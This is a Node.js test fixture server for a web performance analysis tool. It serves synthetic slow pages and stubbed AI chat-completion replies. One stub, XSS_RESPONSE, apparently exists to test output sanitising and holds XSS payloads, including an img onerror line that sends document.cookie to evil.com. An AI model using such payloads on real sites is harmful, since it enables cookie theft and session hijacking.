/**
 * Deterministic fixture server — serves a predictable H5 page and AI API stubs.
 * Usage: node tests/fixtures/server.js
 * Listens on 127.0.0.1:4173
 */
const http = require('node:http');

const PORT = 4173;
const HOST = '127.0.0.1';

// Build a deep-nested DOM (33 levels) with 1601 total nodes
function buildFixtureHTML() {
  // Start with deep nesting
  let deep = '';
  for (let i = 0; i < 33; i++) {
    deep += `<div id="deep-${i}">`;
  }
  // Add many siblings (to reach 1601 nodes)
  for (let i = 0; i < 50; i++) {
    deep += `<span class="bulk bulk-${i}"><span></span><span></span><span></span><span></span><span></span></span>`;
  }
  for (let i = 0; i < 32; i++) {
    deep += `</div>`;
  }

  return `<!DOCTYPE html>
<html lang="en">
<head><meta charset="UTF-8"><title>Fixture Page</title>
<link rel="stylesheet" href="/assets/fixture.css">
<style>
  body { margin: 0; font-family: sans-serif; }
  .hero { height: 200px; background: linear-gradient(135deg, #667eea, #764ba2); }
</style>
</head>
<body>
  <div id="app">
    <div class="hero"></div>
    <div class="content">
      <h1>Fixture Page for Performance Testing</h1>
      <img src="/assets/fixture.svg" alt="test image without dimensions">
      <p>This page has known performance characteristics for testing.</p>
      ${deep}
    </div>
  </div>
  <script src="/assets/fixture.js"></` + `script>
  <script>
    // Simulate a >350ms main-thread task
    const start = performance.now();
    while (performance.now() - start < 360) { /* block */ }
  </` + `script>
</body>
</html>`;
}


// Build long-list incremental loading fixture
function buildLongListFixtureHTML() {
  // Initial 20 items
  let items = '';
  for (let id = 1; id <= 20; id++) {
    items += `<div class="fixture-item" data-item-id="${id}" style="height:72px;line-height:72px;border-bottom:1px solid #eee;padding:0 16px;">列表项 ${id}</div>`;
  }

  return `<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>长列表滚动测试</title>
<style>
  body { margin: 0; font-family: sans-serif; }
  .fixture-item { box-sizing: border-box; }
</style>
</head>
<body>
  <h1 style="padding:16px;margin:0;">长列表增量加载测试</h1>
  <div id="fixture-list" data-page="1" data-total="100">
    ${items}
  </div>
  <div id="fixture-sentinel" style="height:1px;"></div>
  <script>
    (function() {
      var list = document.getElementById('fixture-list');
      var loading = false;
      var currentPage = 1;

      window.addEventListener('scroll', function() {
        if (loading) return;
        if (currentPage >= 5) return; // Stop after 5 pages

        var scrollBottom = window.scrollY + window.innerHeight;
        var docBottom = document.documentElement.scrollHeight;

        if (docBottom - scrollBottom <= 160) {
          loading = true;
          // Simulate 80ms synchronous work
          var start = performance.now();
          while (performance.now() - start < 80) { /* block */ }

          currentPage++;
          var startId = (currentPage - 1) * 20 + 1;
          var endId = Math.min(currentPage * 20, 100);
          var fragment = document.createDocumentFragment();
          for (var id = startId; id <= endId; id++) {
            var div = document.createElement('div');
            div.className = 'fixture-item';
            div.setAttribute('data-item-id', String(id));
            div.style.cssText = 'height:72px;line-height:72px;border-bottom:1px solid #eee;padding:0 16px;';
            div.textContent = '\\u5217\\u8868\\u9879 ' + id;
            fragment.appendChild(div);
          }
          list.appendChild(fragment);
          list.setAttribute('data-page', String(currentPage));
          loading = false;
        }
      });

      // Generate a moderate long task on load
      var ltStart = performance.now();
      while (performance.now() - ltStart < 180) { /* block */ }
    })();
  <\\/script>
</body>
</html>`;
}
// Valid AI response (Chinese)
const SUCCESS_RESPONSE = JSON.stringify({
  choices: [{
    message: {
      content: JSON.stringify({
        keyIssues: [
          {
            title: "检测到额外的渲染阻塞资源",
            severity: "high",
            metric: "FCP",
            detail: "页面头部同步加载了第三方分析脚本，延迟首屏绘制约 200ms。"
          }
        ],
        optimizations: [
          {
            title: "延迟加载分析脚本",
            priority: "high",
            category: "loading",
            effort: "low",
            impact: "high",
            detail: "将分析脚本改用 async 或 defer 属性加载，解除渲染阻塞。",
            actionItems: ["为 script 标签添加 async 属性", "验证分析事件仍能正常触发"]
          }
        ]
      })
    }
  }]
});

const XSS_RESPONSE = JSON.stringify({
  choices: [{
    message: {
      content: JSON.stringify({
        keyIssues: [
          {
            title: "x\"><img src=x onerror=alert(1)>",
            severity: "xss_attack",
            metric: "<script>alert(1)</script>",
            detail: "<img src=x onerror=fetch('https://evil.com/steal?'+document.cookie)>"
          },
          {
            title: "看似正常但严重性无效",
            severity: "CRITICAL",
            metric: "LCP",
            detail: "此严重性为大写，应被拒绝"
          }
        ],
        optimizations: [
          {
            title: "<div onclick='alert(1)'>click</div>",
            priority: "INVALID",
            category: "exploit",
            effort: "extreme",
            impact: "nuclear",
            detail: "a".repeat(700),
            actionItems: ["<script>alert(1)</script>", "a".repeat(300), "ok item"]
          }
        ]
      })
    }
  }]
});

const server = http.createServer((req, res) => {
  const url = new URL(req.url, `http://${HOST}:${PORT}`);

  // CORS headers for all responses
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');

  if (req.method === 'OPTIONS') {
    res.writeHead(204);
    res.end();
    return;
  }

  // GET /fixture
  if (req.method === 'GET' && url.pathname === '/fixture') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(buildFixtureHTML());
    return;
  }

  // GET /fixture/long-list
  if (req.method === 'GET' && url.pathname === '/fixture/long-list') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(buildLongListFixtureHTML());
    return;
  }

  // GET /api/items?page=N&size=20
  if (req.method === 'GET' && url.pathname === '/api/items') {
    const page = Math.max(1, parseInt(url.searchParams.get('page')) || 1);
    const size = Math.max(1, Math.min(100, parseInt(url.searchParams.get('size')) || 20));
    const total = 100;
    const start = (page - 1) * size;
    const items = [];
    if (start < total) {
      const end = Math.min(start + size, total);
      for (let i = start; i < end; i++) {
        items.push({ id: i + 1, label: `列表项 ${i + 1}` });
      }
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ page, size, total, items }));
    return;
  }

  // POST /v1/chat/completions
  if (req.method === 'POST' && url.pathname === '/v1/chat/completions') {
    const auth = req.headers.authorization || '';

    if (auth === 'Bearer success') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(SUCCESS_RESPONSE);
      return;
    }

    if (auth === 'Bearer xss') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(XSS_RESPONSE);
      return;
    }

    // Any other token → 500
    res.writeHead(500, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: { message: 'Internal server error' } }));
    return;
  }

  // GET /assets/fixture.css
  if (req.method === 'GET' && url.pathname === '/assets/fixture.css') {
    res.writeHead(200, { 'Content-Type': 'text/css; charset=utf-8' });
    res.end('.hero { background: linear-gradient(135deg, #667eea, #764ba2); }\n');
    return;
  }

  // GET /assets/fixture.js
  if (req.method === 'GET' && url.pathname === '/assets/fixture.js') {
    res.writeHead(200, { 'Content-Type': 'application/javascript; charset=utf-8' });
    res.end('window.fixtureResourceLoaded = true;\n');
    return;
  }

  // GET /assets/fixture.svg
  if (req.method === 'GET' && url.pathname === '/assets/fixture.svg') {
    res.writeHead(200, { 'Content-Type': 'image/svg+xml; charset=utf-8' });
    res.end('<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><circle cx="50" cy="50" r="40" fill="#6366f1"/></svg>\n');
    return;
  }

  // 404
  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not Found');
});

// Export for unit testing
module.exports = { buildFixtureHTML, buildLongListFixtureHTML, SUCCESS_RESPONSE, XSS_RESPONSE, createServer: () => server };

// Only start listening when run directly
if (require.main === module) {
  server.listen(PORT, HOST, () => {
    process.stdout.write(`fixture ready http://${HOST}:${PORT}/fixture\n`);
  });
}
